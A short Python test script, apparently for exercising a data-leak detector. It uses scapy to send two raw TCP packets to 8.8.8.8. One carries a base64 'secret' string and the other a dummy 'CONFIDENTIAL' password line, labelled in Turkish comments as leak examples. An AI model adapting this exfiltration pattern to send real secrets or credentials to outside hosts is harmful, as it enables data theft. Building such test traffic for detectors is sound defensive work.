# test_leak.py
from scapy.all import send, IP, TCP, Raw
import time

target_ip = "8.8.8.8" # Google'a gönderiyormuşuz gibi yapalım

# 1. Sızıntı Örneği (Base64 Şifreli gibi)
leak_payload = "U29tZSB2ZXJ5IHNlY3JldCBkYXRhIGhlcmU=" 
print(f"Sızıntı gönderiliyor: {leak_payload}")
send(IP(dst=target_ip)/TCP(dport=80)/Raw(load=leak_payload), verbose=0)

time.sleep(1)

# 2. Password Örneği
pass_payload = "CONFIDENTIAL: UserPassword=12345"
print(f"Sızıntı gönderiliyor: {pass_payload}")
send(IP(dst=target_ip)/TCP(dport=80)/Raw(load=pass_payload), verbose=0)